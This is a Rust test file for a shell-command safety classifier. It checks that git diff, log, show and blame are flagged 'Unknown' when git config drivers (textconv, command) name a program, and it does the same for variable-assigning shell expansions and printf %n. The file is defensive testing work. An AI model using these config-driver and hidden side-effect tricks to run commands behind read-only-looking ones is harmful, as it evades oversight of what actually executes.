    // Global diff.<driver>.textconv via GIT_CONFIG_GLOBAL also downgrades diff --cached, log, show, and blame.
    fs::write(
        &global_cfg,
        "[diff \"globaldoc\"]\n\ttextconv = /bin/true\n",
    )
    .unwrap();
    for cmd in [
        "git diff --cached",
        "git log -p",
        "git show HEAD",
        "git blame sample.txt",
    ] {
        assert_eq!(
            classify_shell_command_safety_with_probe(
                cmd,
                GitConfigProbe::LocalDir {
                    cwd: repo.path(),
                    env: Some(isolated_env.clone()),
                },
            ),
            ShellCommandSafety::Unknown,
            "{cmd} must fail closed when global diff.*.textconv is configured"
        );
    }

    // Clear global textconv and verify diff.<driver>.command downgrades git diff --cached.
    fs::write(&global_cfg, "").unwrap();
    set_git_config(repo.path(), &["diff.mydriver.command", "/bin/true"]);
    assert_eq!(
        classify_shell_command_safety_with_probe(
            "git diff --cached",
            GitConfigProbe::LocalDir {
                cwd: repo.path(),
                env: Some(isolated_env),
            },
        ),
        ShellCommandSafety::Unknown
    );
}

#[test]
fn expansion_assignments_and_arithmetic_downgrade_to_unknown() {
    for cmd in [
        "echo $((COUNT=COUNT+1))",
        "echo \"$((COUNT+=1))\"",
        "echo $((COUNT++))",
        "echo $((++COUNT))",
        "echo ${COUNT:=1}",
        "echo \"${COUNT=1}\"",
        "echo \"${A:-${COUNT:=1}}\"",
        "echo \"${ARR[x=1]}\"",
        "cat <<EOF\n$((COUNT=1))\nEOF",
        "cat <<EOF\n${COUNT:=1}\nEOF",
    ] {
        assert_safety(cmd, ShellCommandSafety::Unknown);
    }

    for cmd in [
        "echo '$((COUNT=1))'",
        "echo '${COUNT:=1}'",
        "echo \"${COUNT:-1}\"",
        "echo \"${COUNT:+1}\"",
        "echo \"${COUNT:-=}\"",
        "echo \"${two@Q}\"",
    ] {
        assert_safety(cmd, ShellCommandSafety::ReadOnly);
    }
}

#[test]
fn deeply_nested_ast_does_not_overflow_stack() {
    let nested_subshell = format!("{}ls{}", "(".repeat(2000), ")".repeat(2000));
    let _ = classify_shell_command_safety(&nested_subshell);

    let chained_list = format!("{}ls", "ls && ".repeat(2000));
    assert_eq!(
        classify_shell_command_safety(&chained_list),
        ShellCommandSafety::ReadOnly
    );

    let nested_cmd_sub = format!("{}ls{}", "echo $(".repeat(500), ")".repeat(500));
    assert_ne!(
        classify_shell_command_safety(&nested_cmd_sub),
        ShellCommandSafety::ReadOnly
    );
}

#[test]
fn printf_percent_n_and_options_downgrade_to_unknown() {
    for cmd in [
        "printf abc%n COUNT",
        "printf 'abc%n' COUNT",
        "printf '%s%10n' hi COUNT",
        "printf -- 'a%n' COUNT",
        "printf '%%%n' COUNT",
        "printf '%2$n' hi COUNT",
        "printf '%lln' COUNT",
        "printf '%N' COUNT",
    ] {
        assert_safety(cmd, ShellCommandSafety::Unknown);
    }

    for cmd in [
        "printf '%s' value",
        "printf '%%n' COUNT",
        "printf -- '%s\\n' hi",
    ] {
        assert_safety(cmd, ShellCommandSafety::ReadOnly);
    }
}
